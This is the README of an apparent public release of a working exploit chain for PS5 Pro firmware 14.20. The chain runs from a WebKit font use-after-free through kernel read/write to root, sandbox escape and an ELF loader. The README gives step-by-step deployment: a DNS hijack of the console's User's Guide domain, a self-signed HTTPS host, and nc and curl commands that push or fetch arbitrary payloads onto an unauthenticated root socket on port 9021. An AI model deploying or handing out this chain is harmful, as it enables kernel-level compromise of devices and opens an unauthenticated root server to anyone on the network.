# PS5 14.20 Full WebKit Chain (PS5 Pro)

Complete, self-contained WebKit exploit chain for **PS5 Pro on retail firmware 14.20**:

CSSFontFace `fontRanges` UAF → native ROP/SROP → GPU stale-PTE fd-table reclaim →
fake pipe kernel read/write → `ucred` root → temporary `security_flags` write →
SceShellUI root-swap sandbox escape → `jitshm` shellcode → ELF loader
(`socksrv` on TCP 9021).

The chain is temporary per boot: a reboot restores the console to its normal state.
It does **not** include or require kstuff.

## Status

- Verified end-to-end on a retail **PS5 Pro, firmware 14.20** on 2026-12-21.
  Verification runs: `rmxx7ovhz-9f8a44813089a780` (initial bundle) and
  `rmxxbe4a1-6fbd395ee0ea09cf` (this release with `host.py`), including raw-ELF
  and HTTPS-URI payload uploads on TCP 9021
  (excerpt: [`evidence/14.20-verified-run.log`](evidence/14.20-verified-run.log)).
- Only PS5 firmware **14.20** is supported. Other firmware versions fail early
  with an explicit `Unsupported firmware` error.
- Verified on one PS5 Pro console/run. Other PS5 models and firmware versions have
  not been tested.

Standalone public mirror of this directory:
[`Unkown607/PS5-14.20-WebKit-Chain`](https://github.com/Unkown607/PS5-14.20-WebKit-Chain).

## What the chain does

1. `CSSFontFace` / `fontRanges` UAF → P45 directed write → K1 `setjmp`/`longjmp` SROP.
2. GPU stale-PTE fd-table reclaim → fake `struct file` → fake pipe kernel read/write.
3. `ucred` patch (`uid`/`euid=0`, authid and capabilities), KASLR recovery, PTE walk.
4. GPU vmid walk + 8 KB leaf patch + GPU DMA physical write to the `LOAD2`
   `security_flags` page (temporary ★Debug Settings unlock, resets on reboot).
5. `allproc` walk + SceShellUI page-table scan + filedesc `cdir/rdir/jdir`
   root swap → sandbox escape (`is_in_sandbox=0`).
6. `jitshm` RWX mapping + native shellcode execution.
7. ELF loader: fetches `/elfldr.elf` from this server, loads it into `jitshm`,
   runs its entry point; `elfldr` attaches to `SceRedisServer`, spawns `socksrv`
   on TCP **9021**.

## Requirements

- A **PS5 Pro on retail firmware 14.20**.
- A PC on the same LAN as the PS5 running **Python 3** and **openssl**.
- Admin/root rights on the PC to bind UDP port 53 and TCP port 443.
- Ability to change the PS5 DNS settings and accept a self-signed HTTPS certificate.
- Wired connection recommended (the first page load downloads around 700 KB of JS).

The PS5 and PC must be able to reach each other on the local network.
No PSN account, game, or external server is needed.

## Repository layout

```
.
├── host.py                  DNS redirect + HTTPS server + beacon sink
├── index.html               entry page served for the User's Guide route
├── fontranges-native.html   same page, kept for direct URLs
├── elfldr.elf               PS5 ELF loader (socksrv on TCP 9021)
├── elfldr-src/              matching elfldr source + GPL-3.0 license
├── src/
│   ├── main.js              loader; refuses firmware other than 14.20
│   ├── core.js              runtime helpers / firmware detection
│   ├── userland.js          native syscall/ROP helpers
│   ├── firmware/
│   │   ├── offsets/14.20.js
│   │   ├── calibration/14.20.js
│   │   └── impl.js
│   ├── webkit/
│   │   ├── arw.js           fontRanges UAF / native read-write chain
│   │   └── fontranges-entry.js
│   ├── native/
│   │   ├── boot.fast.js     default fast path (recommended)
│   │   ├── boot.original.js full diagnostic fallback (`?full=1`)
│   │   ├── boot.js          copy of boot.original.js
│   │   ├── rop.js, call.js, arena.js
│   └── poc/payload.js
├── evidence/14.20-verified-run.log
├── LICENSE                  MIT (see Credits)
└── .gitignore
```

## Quick start

### 1. Start the host PC

```sh
git clone https://github.com/ZigZagBoi1/V14.00-v14.23-Research.git
cd V14.00-v14.23-Research/payloads/14.20-full
sudo python3 host.py
```
(Or clone the standalone mirror `Unkown607/PS5-14.20-WebKit-Chain` and run the same command from its root.)

`host.py` starts:

- a DNS responder on UDP 53 answering `manuals.playstation.net` with the host IP;
- an HTTPS server on TCP 443 serving this directory;
- a beacon sink (`/beacon/*`) that prints progress to the terminal and appends it
  to `beacons.log`.

On first run it generates a self-signed certificate (`certs/localhost.pem`) with
`openssl`. If the detected IP is wrong, run `sudo python3 host.py --ip <PC-LAN-IP>`.
Make sure the firewall allows UDP 53, TCP 443 and (later) TCP 9021. If you serve
URI payloads over HTTP, allow that HTTP port too (or fetch them via HTTPS through
`host.py`).

### 2. Point the PS5 DNS at the host PC

On the PS5:

1. **Settings → Network → Set Up Internet Connection → (your connection) → Advanced Settings → DNS Settings**
2. Set **Primary DNS** to the PC's LAN IP (printed by `host.py`) and
   **Secondary DNS** to `0.0.0.0`.
3. Apply the settings.

### 3. Open the User's Guide

On the PS5 open **Settings → User's Guide**. The console requests
`manuals.playstation.net`, which `host.py` redirects to this bundle's `index.html`.

- Accept the self-signed certificate prompt the first time.
- The page shows a console log (black screen with text) and keeps running.
- Watch the host terminal: progress beacons (`p12fd-*`, `p12sh-*`, `p12esc2-*`)
  appear line by line.
- Keep the User's Guide page open until the chain finishes.

The run is complete when the host terminal shows the final verdict:

```
[beacon] VERDICT | P12FD_GPU_WRITE|...|jxOk=1|...
```

and the page log contains:

```
p12esc2-elx-fetch: status=200 | len=394480 | magic=7f454c46
p12esc2-elx-loaded: ... mainRet=0
p12esc2-elx-ret: out=0
```

The console should also show a notification like
`Serving ELF loader on <PS5-IP>:9021`.

Check from the PC:

```sh
nc -vz <PS5-IP> 9021
```

## Sending payloads after the chain

When the chain finishes, `elfldr` has started a background socket server on
**TCP 9021** on the PS5. It accepts:

- a raw ELF payload;
- an HTTP(S) URL (`http://...` / `https://...`) to fetch a payload;
- a console path such as `file:/data/payload.elf`.

Payload output comes back over the same TCP connection.

Raw ELF upload:

```sh
nc -N <PS5-IP> 9021 < payload.elf
# older netcat:  nc -q0 <PS5-IP> 9021 < payload.elf
```

Fetch a payload over HTTP (serve it on the PC, e.g. `python3 -m http.server 8000`):

```sh
echo "http://<PC-IP>:8000/payload.elf" | nc -N <PS5-IP> 9021
# or
curl "http://<PS5-IP>:9021?uri=http://<PC-IP>:8000/payload.elf"
```

> **Security warning:** TCP 9021 is an unauthenticated root-level payload server
> bound to `0.0.0.0`. Anyone on your LAN who can reach it can send code to the
> console. Only use it on a trusted network, never expose it to the internet, and
> reboot the console when you are done to remove it.

If port 9021 is not reachable, close and reopen **User's Guide** from Settings and
wait for the final `p12esc2-elx-ret` beacon again. Keep the User's Guide page open
until you are finished.

## Troubleshooting

| Symptom | Cause / fix |
| --- | --- |
| Page shows `Unsupported firmware ...; this bundle supports PS5 firmware 14.20 only` | Console is not on firmware 14.20. |
| User's Guide shows the normal Sony page or errors | DNS not applied. Check the PS5 DNS settings and that `host.py` prints the correct `--ip`. Disable/re-enable the internet connection or reboot the PS5. |
| `permission denied binding ... port 53/443` | Run `host.py` with `sudo`/root, or stop the service already using the port (`lsof -i :443`). |
| Certificate prompt on the PS5 | Accept it on the first User's Guide load. If you dismissed it, close and reopen User's Guide. |
| Page loads but the chain stops or never finishes | Close **User's Guide** completely and reopen it from Settings (fresh WebContent process). Do not use reload. If it still fails, power-cycle the console and retry. |
| `p12esc2-elx-fetch` fails / 404 | Serve the bundle through `host.py` from the repository root; `elfldr.elf` is fetched from `/elfldr.elf`. |
| Port 9021 closed | Wait for `p12esc2-elx-ret: out=0`; reopen User's Guide if needed; check the PC firewall allows TCP 9021 to the PS5. |
| Nothing appears in the host terminal | The PS5 is not reaching the host; verify LAN connectivity, DNS IP, and firewall rules for UDP 53 / TCP 443. |

Local test of the host server without the console:

```sh
python3 host.py --port 8443 --no-dns --ip 127.0.0.1
curl -k -A 'Mozilla/5.0 (PlayStation; PlayStation 5/14.20)' \
  https://127.0.0.1:8443/document/en/ps5/index.html
```

## Hashes

| File | SHA-256 |
| --- | --- |
| `src/native/boot.fast.js` | `2281932ab5fba5581e3587b66b8b55bff120be4b66b134cac1b845370de9e18f` |
| `src/native/boot.original.js` = `src/native/boot.js` | `b367661f01f894276804345d52133445ce45b8e53d43e9dde4e031376c1f2154` |
| `src/main.js` | `02404b140eac102386eb6c62c99fb08c15ccc7440580816669ee408c1ae34a92` |
| `elfldr.elf` | `414b08604a058c6a464b13bdbc43b1cc200096bdbd1b16412b31c360e3856b84` |
| `index.html` = `fontranges-native.html` | `440d280c84456457244893d9b01cf56c4f6ca375f14b079dacd0f280a191df9d` |

`elfldr.elf` (394480 bytes) was built from
[ps5-payload-dev/elfldr](https://github.com/ps5-payload-dev/elfldr) commit
`569a642092ede64a5fc15f5f859d810bc20fe6e3` (v0.50); the matching source is in
`elfldr-src/`.

### Verified runs

- `rmxx7ovhz-9f8a44813089a780` — initial bundle, pre-sanitization `boot.fast.js`
  SHA-256 `ad173131ab09aa8f2e4a930977f7977919e05f9e9e1dbc25b1488478ebf2f7eb`.
- `rmxxbe4a1-6fbd395ee0ea09cf` — this release (sanitized `boot.fast.js` SHA-256
  `2281932ab5fba5581e3587b66b8b55bff120be4b66b134cac1b845370de9e18f`,
  `host.py`, `index.html`), served through the User's Guide route. After the
  chain finished, TCP 9021 accepted a raw test ELF and an HTTPS URI payload; both
  returned `P1420_HELLO_OK|uid=0`.

Changes since the initial run: the diagnostic `/user/home/<id>` probe now derives
the per-user directory from the listing instead of hardcoding a console ID
(verified in this run: `p12fs-open-uhid fd=0x00000809`), `main.js` rejects
firmware other than 14.20, calibration/offset metadata is updated, and
`host.py`/README/evidence were added. The exploit logic in `boot.fast.js` and the
`elfldr.elf` binary are unchanged.

## Credits & license

This bundle builds on:

- **Galberik userland** by [Andrew-dll](https://github.com/Andrew-dll) (`galberik-userland`).
- The PS5 14.x research repository
  [ZigZagBoi1/V14.00-v14.23-Research](https://github.com/ZigZagBoi1/V14.00-v14.23-Research)
  and its 14.00/14.10/14.20 work.
- **ps5-payload-elfldr** by John Törnblom / [ps5-payload-dev](https://github.com/ps5-payload-dev/elfldr)
  (GPL-3.0-or-later; source and `LICENSE` in `elfldr-src/`).

The repository code is licensed under the MIT License; see [`LICENSE`](LICENSE).
`elfldr-src/` remains under GPL-3.0-or-later as stated in its own `LICENSE`.

Use on your own console only. This software modifies kernel memory, can crash the
console, and comes with no warranty.
